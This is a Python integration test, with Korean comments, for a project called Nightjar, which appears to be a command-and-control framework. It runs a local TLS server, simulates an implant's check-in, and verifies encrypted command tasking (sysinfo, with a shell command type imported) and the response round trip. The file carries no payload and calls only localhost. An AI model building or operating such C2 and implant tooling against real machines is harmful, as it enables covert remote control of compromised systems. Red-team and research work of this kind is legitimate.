"""Nightjar 통합 테스트 — C2 서버 + 임플란트 왕복 검증.

로컬에서 C2 서버를 띄우고, 임플란트를 시뮬레이션해서
체크인 → 명령 → 응답 흐름을 검증한다.

사용: python3 test_integration.py
"""
import base64
import json
import os
import ssl
import sys
import threading
import time
import urllib.request
import urllib.error

# 경로 설정
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "c2"))
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "implant"))

from crypto import generate_key, encrypt_b64, decrypt_b64
from protocol import Command, Response, CMD_SYSINFO, CMD_SHELL, CMD_SLEEP


def _http_post(url: str, data: dict, ctx: ssl.SSLContext) -> dict:
    body = json.dumps(data).encode()
    req = urllib.request.Request(
        url, data=body,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, context=ctx, timeout=10) as r:
            return json.loads(r.read().decode())
    except urllib.error.HTTPError as e:
        return {"error": f"HTTP {e.code}", "body": e.read().decode()[:200]}
    except Exception as e:
        return {"error": str(e)}


def _http_get(url: str, ctx: ssl.SSLContext) -> dict:
    req = urllib.request.Request(url)
    try:
        with urllib.request.urlopen(req, context=ctx, timeout=10) as r:
            return json.loads(r.read().decode())
    except Exception as e:
        return {"error": str(e)}


def test_beacon_flow(c2_url: str, ctx: ssl.SSLContext):
    """체크인 → 명령 수신 → 응답 전송 → 검증."""
    print(f"[*] C2: {c2_url}")

    # 1. 첫 체크인 (새 에이전트)
    resp = _http_post(f"{c2_url}/beacon", {
        "agent_id": "test-agent-001",
        "hostname": "TEST-PC",
        "username": "testuser",
        "os_info": "Windows 10 10.0.19045",
        "ip": "192.168.1.50",
    }, ctx)

    assert resp.get("new") is True, f"첫 체크인 실패: {resp}"
    key = base64.b64decode(resp["key"])
    print(f"[✓] 첫 체크인 OK, 키 수신 ({len(key)} bytes)")

    # 2. sysinfo 명령 전송 (C2 admin API)
    cmd_resp = _http_post(f"{c2_url}/admin/agents/test-agent-001/command", {
        "cmd": CMD_SYSINFO, "args": {},
    }, ctx)
    assert cmd_resp.get("ok"), f"명령 전송 실패: {cmd_resp}"
    print(f"[✓] sysinfo 명령 전송 OK (id={cmd_resp['id']})")

    # 3. 임플란트 체크인 → 명령 수신
    resp = _http_post(f"{c2_url}/beacon", {
        "agent_id": "test-agent-001",
        "hostname": "TEST-PC",
        "username": "testuser",
        "os_info": "Windows 10",
        "ip": "192.168.1.50",
    }, ctx)

    assert "commands" in resp and len(resp["commands"]) > 0, f"명령 미수신: {resp}"
    print(f"[✓] 명령 {len(resp['commands'])}개 수신")

    # 4. 명령 복호화
    dec = decrypt_b64(key, resp["commands"][0])
    received_cmd = Command.from_json(dec.decode())
    assert received_cmd.cmd == CMD_SYSINFO, f"명령 불일치: {received_cmd.cmd}"
    print(f"[✓] 명령 복호화 OK: {received_cmd.cmd}")

    # 5. 응답 전송
    result = Response(cmd=CMD_SYSINFO, id=received_cmd.id, ok=True, data={"hostname": "TEST-PC"})
    enc_resp = encrypt_b64(key, result.to_json().encode())

    resp = _http_post(f"{c2_url}/beacon", {
        "agent_id": "test-agent-001",
        "response": enc_resp,
    }, ctx)

    assert "error" not in resp, f"응답 전송 실패: {resp}"
    print(f"[✓] 응답 전송 OK")

    # 6. C2 admin API 로 응답 확인
    responses = _http_get(f"{c2_url}/admin/agents/test-agent-001/responses", ctx)
    assert isinstance(responses, list) and len(responses) > 0, f"응답 확인 실패: {responses}"
    assert responses[-1]["cmd"] == CMD_SYSINFO
    assert responses[-1]["ok"] is True
    print(f"[✓] C2 응답 확인 OK: {responses[-1]['cmd']}")

    # 7. 에이전트 목록 확인
    agents = _http_get(f"{c2_url}/admin/agents", ctx)
    assert isinstance(agents, list) and len(agents) == 1
    assert agents[0]["agent_id"] == "test-agent-001"
    assert agents[0]["hostname"] == "TEST-PC"
    print(f"[✓] 에이전트 목록 확인 OK")

    print("\n[✓✓] 전체 흐름 검증 완료")


def main():
    from server import C2Server, _gen_self_signed
    import ssl as ssl_mod

    # 임시 인증서
    cert_path = os.path.join(os.path.dirname(__file__), "test_cert.pem")
    key_path = os.path.join(os.path.dirname(__file__), "test_key.pem")

    if not os.path.exists(cert_path):
        _gen_self_signed(cert_path, key_path)

    server = C2Server()

    # Flask 내장 서버 + TLS (ssl_context)
    port = 18443
    t = threading.Thread(
        target=server.app.run,
        kwargs={
            "host": "127.0.0.1",
            "port": port,
            "ssl_context": (cert_path, key_path),
            "debug": False,
            "use_reloader": False,
            "threaded": True,
        },
        daemon=True,
    )
    t.start()
    time.sleep(1.5)

    # 클라이언트 ctx
    ctx = ssl_mod.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl_mod.CERT_NONE

    c2_url = f"https://127.0.0.1:{port}"
    test_beacon_flow(c2_url, ctx)

    # 정리
    for p in (cert_path, key_path):
        if os.path.exists(p):
            os.remove(p)
    print("[*] 테스트 완료, 정리")


if __name__ == "__main__":
    main()
